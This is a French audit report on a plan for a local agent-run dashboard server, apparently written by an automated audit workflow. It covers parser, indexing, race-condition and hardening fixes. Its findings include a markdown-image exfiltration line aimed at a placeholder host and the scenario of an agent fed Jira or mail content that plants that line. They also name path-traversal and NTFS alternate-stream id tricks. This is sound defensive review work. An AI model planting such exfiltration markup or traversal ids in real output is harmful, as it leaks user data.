# Enterprise Plan Audit Report

**Plan :** .paul/phases/02-voir/02-01-PLAN.md
**Audité le :** 2026-10-15
**Verdict :** conditionnellement acceptable ; prêt pour APPLY une fois les upgrades appliqués

---

## 1. Verdict exécutif

Conditionnellement acceptable. L'architecture fixée par le grilling est saine. Le plan, lui, aurait livré un serveur qui casse à la première lecture du vrai journal et qui écrit dans un autre dossier que celui qu'il lit. Je ne l'aurais pas signé en l'état. Quatre défauts suffisaient à le bloquer :

1. **Le parseur décrit ne lit pas le journal réel.** Le fichier est en CRLF. Une regex terminée par `$` échoue donc sur chaque ligne qui garde son `\r`. Les chemins contiennent des espaces (`OneDrive - iSYBUY`), et la règle « chemin = dernier token » ne trouve jamais un rapport. Les comptes annoncés (16 entrées, « ≥ 18 ») ne correspondent pas à ce que le parseur produit : 18 entrées, 17 après dédoublonnage, 19 lignes en tout.
2. **Deux sources pour le dossier `runs/`.** `RunIndex` recevait son propre `runsDir`, alors que `markOrphan`, `readMeta` et `readMarks` passent par `runsDir()` (variable `AGENTICOS_RUNS_DIR`). En test comme en production, l'index pouvait lire un dossier pendant que le marqueur d'orphelins écrivait dans un autre.
3. **La règle du boot se calculait sur le `now` injecté** (`bootTime(now) = now - uptime`). Un test qui décale `now` décale aussi le boot, et marque ECHEC un run vivant. Le plan ne disait pas non plus que la règle couvre la branche « sans pid ».
4. **Le dashboard aurait servi d'outil d'exfiltration.** `skipHtml` neutralise le HTML, mais les images markdown restent rendues. Un agent nourri de Jira ou de mails qui écrit `![](https://hôte/?d=…)` dans un CR fait partir une requête dès qu'Arnaud l'ouvre. Le plan ne prévoyait aucune CSP. M3 posera un bouton « Autoriser et continuer » sur cette même page.

S'y ajoutent des défauts qui auraient fait échouer l'APPLY sans rien de subtil. `.gitignore` contient `*.log` et avale la fixture du journal. `vite build` lancé depuis la racine ne trouve pas `web/vite.config.ts`. Avec `--port 0`, la garde construite sur le port 0 répond 403 à tout. L'avertissement de build périmé, décidé au grilling, manque. La balise `<files>` de la tâche 1 se ferme par `</name>`. Enfin, le critère « le serveur n'écrit jamais `meta.json` » contredit AC-2, qui exige que le serveur marque les orphelins.

## 2. Ce qui est solide

- **ADR-0010 est appliquée au bon endroit.** Le retrait de `updateMeta` dans `startWorker` ferme la course lanceur/worker. J'ai vérifié qu'aucun test ni chemin de code ne dépend du pid écrit par le lanceur. `run-cli.test.ts` AC-1 et AC-4 lisent le pid après le démarrage du worker, et `runs.test.ts` le pose lui-même. Les marques vont dans `marks.json`, à part.
- **Le serveur reste reconstructible** (ADR-0002, ADR-0003). L'index ne contient rien qui ne se relise depuis `runs/`, et l'`epoch` permettra à 02-03 de forcer un rechargement complet côté client.
- **La surface d'attaque est réduite.** Le serveur écoute sur `127.0.0.1` en dur, refuse un `Host` étranger (DNS rebinding), exige `X-AgenticOS` sur tout non-GET (une requête cross-origin déclenche alors un preflight jamais accordé) et sert les outputs par index `n`, jamais par un chemin. Le markdown est rendu sans `rehype-raw`.
- **L'adaptateur AgentPO est neutre.** Il est déclaré comme adaptateur de transition, sa configuration vit dans les données (`legacy_journal`), et les routines comme les états restent hors de `src/`.
- **Les tests tournent sur un vrai serveur**, sur un port éphémère, avec `AGENTICOS_RUNS_DIR` et `AGENTICOS_DIST_DIR`. Les fixtures sont tirées du réel : run de schéma M0, journal du 15 octobre.
- **`serveStatic` (@hono/node-server 2.1.5), vérifié dans le code installé**, refuse `%`, `..`, `\` et `//`. Il accepte un `root` absolu. Le repli SPA des URL `legacy%3A…` fonctionne donc comme prévu.

## 3. Failles et risques latents

1. **Parseur contre le journal réel.** CRLF ; chemins avec espaces ; `ECHEC update_graph code=1 4s : …` (étape **et** durée) ; `ECHEC claude.cmd introuvable` (`Invoke-Routine.ps1` l. 40, sans ` : `). Un `\d+s` situé après ` : ` (dans un message) aurait été pris pour une durée. Les règles d'ECHEC (« texte après ` : ` » contre « tout ce qui suit l'état ») se contredisaient.
2. **Décomptes faux.** Le journal compte 16 lignes de fin. Il faut y ajouter 2 `DEBUT` orphelins (9 octobre 09:22:54, 14 octobre 16:47:41) qui deviennent des ECHEC, et retirer 1 doublon (le 13 octobre). Le résultat est 17 entrées héritées affichées et 19 lignes au total. L'objectif (« 16 entrées héritées »), les critères de succès et les vérifications (« ≥ 18 ») ne concordaient pas.
3. **Confinement des rapports hérités.** Le plan disait « sous `journalDir` » sans méthode. Un `startsWith` laisserait passer `routines-evil\`, et rien ne traitait les jonctions. Plus grave pour l'exécution : la fixture garde les chemins absolus réels d'AgentPO. Les deux faux rapports du test n'auraient jamais été atteignables, et tout rapport aurait renvoyé « hors dossier ».
4. **Frontière d'autorisation sur les ids.** Le filtre `/^[A-Za-z0-9._:|-]+$/` laisse passer `:`. Sous Windows, `runs\x:y\meta.json` désigne un flux NTFS alternatif. Le filtre refuse aussi `_` alors qu'une routine est `\S+`. Le seul contrôle robuste consiste à résoudre l'id par l'index et à ne lire que les chemins de l'entrée indexée.
5. **Index face à OneDrive.**
   - Un échec de lecture mettait-il à jour le `stat` mémorisé ? Si oui, l'entrée ne se relisait plus jamais.
   - `errors[]`, plafonné sans clé, se serait rempli du même message à chaque balayage.
   - Un `readdir` en échec pouvait vider l'index.
   - Une exception dans un callback de `setInterval` (par exemple `markOrphan` après 20 tentatives) tue le process.
   - `stop()` ferme le watcher, ce qui émet `close` et le réarme.
   - Une copie de dossier par OneDrive porte le `meta.id` de l'original.
6. **Détection sans watcher.** Le tick de 2 s ne relisait que les runs EN_COURS déjà connus. Watcher mort, un run planifié n'apparaissait qu'au balayage de 60 s, et AC-3 (< 3 s) ne tenait que grâce à un accélérateur que le grilling déclare non fiable.
7. **Écrivain unique incomplet.**
   - Un worker qui démarre après le délai de 60 s trouve son run marqué « jamais démarré » et l'exécute quand même, en réécrivant le statut. Retirer le pid du lanceur élargit cette fenêtre.
   - Un `error` tardif après `spawn` fait écrire le lanceur pendant que le worker tourne.
   - `report.md` s'écrit par `writeFileSync`, sans tentatives. C'est la cause « OK devenu ECHEC » que l'ADR veut fermer, et le serveur lit désormais ce fichier.
8. **Démarrage rapide de Windows.** Avec Hiberboot, `os.uptime()` ne repart pas de zéro après un « arrêt » suivi d'un démarrage. La règle du boot d'ADR-0010 ne couvre alors que les vrais redémarrages, et un pid réattribué peut encore laisser un run EN_COURS à vie. C'est une limite de la décision, pas du plan. Corriger sans nouvelle ADR créerait un second écrivain : un délai d'âge, par exemple, se tromperait sur un PC en veille pendant un run. On la mesure, on la consigne, on la fait arbitrer.
9. **Dev et build.**
   - Vite cherche sa config dans le dossier courant, et `root: 'web'` se résout depuis ce dossier.
   - Sans `changeOrigin`, le proxy transmet `Host: 127.0.0.1:5173` et la garde rejette tout en mode dev.
   - Avec `--port 0`, la garde était construite avant de connaître le port réel.
   - `@types/react-dom` est déjà installé en 19.3.0, pas en 19.3.1.
10. **Hermétisme et déterminisme des tests.**
    - `agenticos serve` sans `--registry` lit le vrai `../AgentPO`, dont le journal change chaque jour.
    - Le run fixture du dédoublonnage, codé en ISO UTC, ne chevauche l'heure locale du journal qu'en fuseau Europe/Paris.
    - Avec `core.autocrlf=true`, les octets de la fixture ne survivent pas à un clone.
11. **Ce que M2 et M3 exigeront.** M2 lancera des runs depuis le dashboard. Il a besoin de la garde `X-AgenticOS: 1` + `Origin`, de l'absence totale de CORS et d'un port fixe que la tâche planifiée ne doit pas doubler (d'où un EADDRINUSE explicite). M3 affichera « Autoriser et continuer » dans une page qui rend un contenu écrit par un agent : la CSP (`script-src 'self'`, `img-src 'self' data:`, `frame-ancestors 'none'`) doit exister avant ce bouton. Ce socle les pose.
12. **Hors périmètre, relevé sans action.** La rétention des transcripts (R16, M5). Le plafond de 3 runs simultanés (ADR-0002), vérifié par le CLI et pas par le serveur.

## 4. Upgrades appliqués au plan

### Must-Have (bloquants)

| # | Constat | Section du plan modifiée | Changement appliqué |
|---|---------|--------------------------|---------------------|
| 1 | Index et `markOrphan` sur deux dossiers différents | Tâche 1 (`RunIndex`, `serve.ts`, robustesse de l'index), AC-2, `<verify>` T1 | Option `runsDir` retirée du constructeur et de `startServer` : `runsDir()` est la seule source ; les tests posent `AGENTICOS_RUNS_DIR` ; grep de contrôle |
| 2 | Heure de boot dérivée du `now` injecté ; branche « sans pid » non couverte | Tâche 1 (précisions ADR-0010), AC-6, tests `runs.test.ts` | `bootTime()` sur l'horloge réelle, `markOrphan(id, now, boot)`, règle avant les deux branches, test avec `now` à +1 jour |
| 3 | « Le serveur n'écrit jamais `meta.json` » contredit AC-2 | Critères de succès, « À éviter » de la tâche 1, `<verify>` T1, limites | Reformulé : écriture par `markOrphan` seulement ; grep étendu à `finishRun`/`writeFileSync` |
| 4 | Lecture en échec, callbacks non protégés, réarmement après `stop()`, `readdir` qui vide l'index | Tâche 1 (robustesse de l'index), AC-2, AC-3 | `stat` mémorisé après succès seulement, erreurs par id, `try/catch` sur tout callback, drapeau `stopped`, aucun retrait sur échec de `readdir` |
| 5 | Ids résolus par chaîne (traversée, flux NTFS par `:`, `_` refusé) | Tâche 1 (`app.ts`, résolution des ids, statique), AC-4 | Résolution par l'index seulement, `legacy:` traité avant tout accès disque, test « chaque id de la liste se résout », chemins statiques encodés, `/assets/*` absent en 404 |
| 6 | Garde construite sur le port 0 | Tâche 1 (`guard.ts`, `serve.ts`), AC-1 | `createGuard(getPort)`, `startServer` asynchrone qui rend le port réel, Host absent et casse testés |
| 7 | Exfiltration par image markdown, pas de CSP | Nouvelle AC-9, AC-7, tâche 1 (en-têtes), tâche 3 (rendu sûr), critères de succès | CSP stricte (`img-src 'self' data:`), `nosniff`, `no-referrer`, `no-store` sur `/api`, `onError` sans pile, aucun CORS, `urlTransform` par défaut, `noreferrer` |
| 8 | Parseur incompatible avec le journal réel | Tâche 2 (grammaire exacte du parseur, compléments de tests), AC-5, faits relevés | Découpage `\r?\n`, BOM retiré par ligne, champs cherchés dans la tête avant ` : `, chemin Windows avec espaces, règle de cause ECHEC, un test par ligne réelle, variante LF |
| 9 | Décomptes 16 / ≥ 18 faux | Objectif, AC-5, `<verify>` T2 et T3, critères de succès | 18 entrées parsées, 17 après dédoublonnage, 19 lignes sur le vrai `runs/` |
| 10 | Confinement des rapports et fixture inatteignable | Tâche 2 (`legacyReport`, tests des rapports) | `realpath` + `path.relative`, extensions `.md`/`.log`, préfixe réécrit vers le `mkdtemp`, cas `routines-evil` → 403 |
| 11 | `.gitignore` `*.log` avale la fixture | Tâche 2 (tests Git, `<files>`), `<verify>` T2, vérification | Négation `!test/fixtures/journal/*.log`, contrôle `git check-ignore` |
| 12 | Avertissement de build périmé (grilling, sujet C) absent | AC-8, tâche 1 (`serve.ts`), vérification | Comparaison des mtime `dist/index.html` / `web/**`, message sur stderr, `distDir` absolu, test depuis un autre dossier courant |
| 13 | `vite build` ne trouve pas `web/vite.config.ts` | Tâche 3 (correctifs de configuration), AC-8 | `--config web/vite.config.ts`, `root: import.meta.dirname`, `outDir` absolu, `base: '/'` |
| 14 | Plan malformé (`<files>…</name>`) et `files_modified` incomplet | Frontmatter, `<files>` des tâches 1 et 2 | Balise corrigée ; ajout de `.gitattributes`, `test/runs.test.ts`, `test/run-cli.test.ts`, `test/registry.test.ts`, `test/fixtures/registry/**` |

### Fortement recommandés

| # | Constat | Section du plan modifiée | Changement appliqué |
|---|---------|--------------------------|---------------------|
| 1 | Worker tardif qui réécrit un run déjà final ; `error` tardif du lanceur | Tâche 1 (précisions ADR-0010), AC-6, limites | Le worker sort sans écrire si le run est final ; drapeau `settled` dans `startWorker` ; écritures du lanceur documentées |
| 2 | `report.md` écrit sans tentatives | Tâche 1, AC-6, limites | `writeTextAtomic` qui partage la boucle 20 × 250 ms |
| 3 | Nouveaux runs invisibles 60 s quand le watcher est mort | Tâche 1 (robustesse de l'index), AC-3 | `readdir` au tick de 2 s, option `watch: false` testée, `persistent: false`, `filename` découpé par `[\\/]`, transcript ignoré |
| 4 | Copie de dossier par OneDrive (`meta.id` ≠ dossier) | Tâche 1, AC-2 | Entrée ignorée et signalée ; clé d'index = nom du dossier |
| 5 | Route des outputs trop confiante | Tâche 1 (outputs et transcript), AC-4 | `n` strict, `realpath` sous `action.cwd`, `filename*` RFC 5987, service par flux |
| 6 | Second serveur sur le port ; paramètre `host` | AC-1, tâche 1 (`serve.ts`), limites | EADDRINUSE → code 1 et message clair ; paramètre `host` supprimé |
| 7 | Tests de serveur dépendants du vrai AgentPO | Tâche 1 (`cli.ts`), tâche 2 (tests serveur) | `serve --registry`, registre fixture `test/fixtures/registry/serve/` |
| 8 | Tests dépendants du fuseau et des fins de ligne | Tâche 2 (tests) | Run fixture construit en heure locale, `.gitattributes -text`, variante LF |
| 9 | `legacy_journal` peu validé ; neutralité non vérifiée | Tâche 2 (registre), `<verify>` T2, vérification | `provider` optionnel, statuts cibles ∈ ADR-0005, clés inconnues signalées, greps de neutralité |
| 10 | Champs des entrées héritées non définis (tri, label, intervalle ouvert, id) | Tâche 2 (grammaire, points 5 à 7) | `createdAt = startedAt`, libellé du registre, clé de tri commune, `[startedAt, now]` pour EN_COURS, id sur la ligne de fin |
| 11 | Proxy Vite rejeté par la garde ; versions | Tâche 3 (correctifs de configuration), faits relevés | `changeOrigin: true`, versions déjà installées (`@types/react-dom` 19.3.0), `web/tsconfig` en `bundler` |
| 12 | Frontmatter illisible, `.log` contenant des backticks, erreurs 500 avec pile, ids non encodés | Tâche 1 (`report`, en-têtes), tâche 2 (`legacyReport`), tâche 3 (`api.ts`) | `yaml.parse` sous `try/catch`, BOM et CRLF tolérés, clôture de code adaptée, `onError` JSON, `encodeURIComponent` |
| 13 | Démarrage rapide Windows qui défait la règle du boot | Vérification | Relevé de `HiberbootEnabled` et de `os.uptime()`, consigné au SUMMARY, écart à arbitrer par une ADR s'il est actif |

### Différés (sans risque)

| # | Constat | Raison du report |
|---|---------|------------------|
| 1 | Battement de cœur du worker ou contrôle d'identité du process, contre la réutilisation de pid quand `os.uptime()` ne repart pas de zéro | Exige une nouvelle ADR (un second écrivain naïf serait pire). Le plan mesure désormais l'exposition et l'écrit au SUMMARY |
| 2 | `markOrphan` appelé par le serveur bloque la boucle d'événements jusqu'à 5 s (`Atomics.wait`) | Ne se produit que lors d'une écriture d'orphelin contestée par un verrou : rare, borné, sans perte |
| 3 | Le CLI qui attend et le serveur peuvent clore ensemble le même run mort | Même statut final des deux côtés ; seul `endedAt` diffère de quelques ms ; aucune donnée d'exécution perdue |
| 4 | L'id d'une entrée héritée EN_COURS change quand sa ligne de fin arrive | Aucune marque n'existe en 02-01 ; l'entrée réapparaît sous son id définitif, rien n'est perdu |
| 5 | Transcript affiché d'un bloc (1,9 Mo observés) | Chargé seulement à l'ouverture du `<details>` ; volume local acceptable ; la route est remplacée par le flux en 02-03 |
| 6 | Rafraîchissement toutes les 5 s, même onglet caché | Une requête locale toutes les 5 s, coût négligeable |
| 7 | Correction NTP de plus de 5 s vers l'avant juste après le boot → faux orphelin | Exige une horloge matérielle très dérivée ; probabilité faible ; même mécanisme de rattrapage que le point 1 |
| 8 | Un worker qui meurt avant d'écrire son pid n'est détecté qu'après 60 s | Conséquence acceptée par ADR-0010 (délai de grâce) |
| 9 | Heure locale sans fuseau dans le journal (changement d'heure entre 2 h et 3 h) | Risque accepté au grilling ; aucune routine ne tourne à ces heures |

## 5. Préparation audit et conformité

- **Preuves.** Après upgrades, chaque transition d'un run garde son auteur : création par le lanceur, exécution par le worker, constat d'orphelin par `markOrphan` avec une cause distincte (« jamais démarré », « disparu sans statut final », « disparu avant le redémarrage »). Aucune autre écriture de `meta.json` n'est possible, et les greps de la vérification le contrôlent.
- **Échecs silencieux.** Une lecture ratée reste visible dans `/api/health` (erreur courante par id), les lignes de journal non conformes sont comptées (`skipped`), et une exception de callback est consignée au lieu de tuer le process. Le démarrage rapide de Windows est mesuré au lieu d'être supposé absent.
- **Frontières.** Aucun chemin n'est construit depuis une requête ; les outputs et les rapports hérités sont confinés par `realpath` ; la CSP borne ce qu'un CR écrit par un agent peut déclencher. AgentPO reste en lecture seule, et la neutralité de `src/` se vérifie par grep.
- **Reproductibilité.** Les tests ne lisent ni le vrai AgentPO ni le fuseau de la machine, et les octets de la fixture survivent à un clone.
- **Traçabilité.** Les décomptes attendus sont exacts (18/17/19) et vérifiables ligne à ligne contre la fixture.

## 6. Barre de release finale

- **Avant de livrer :** AC-1 à AC-9 vertes ; les 22 lignes réelles du journal testées une à une ; greps d'écrivain unique et de neutralité vides ; `git check-ignore` vide sur la fixture ; navigateur sans violation CSP ni requête externe sur le CR piégé ; second `serve` refusé proprement ; relevé du démarrage rapide consigné au SUMMARY.
- **Risques restants :** les différés ci-dessus. Le plus sérieux est le n° 1 (réutilisation de pid avec le démarrage rapide), à arbitrer par ADR selon le relevé.
- **Signature :** oui, avec les upgrades appliqués.

---

**Résumé :** Applied 14 must-have + 13 strongly-recommended upgrades. Deferred 9 items.
**Statut du plan :** mis à jour et prêt pour APPLY

---
*Audit réalisé par le workflow PAUL Enterprise Audit*
*Version du gabarit d'audit : 1.0*
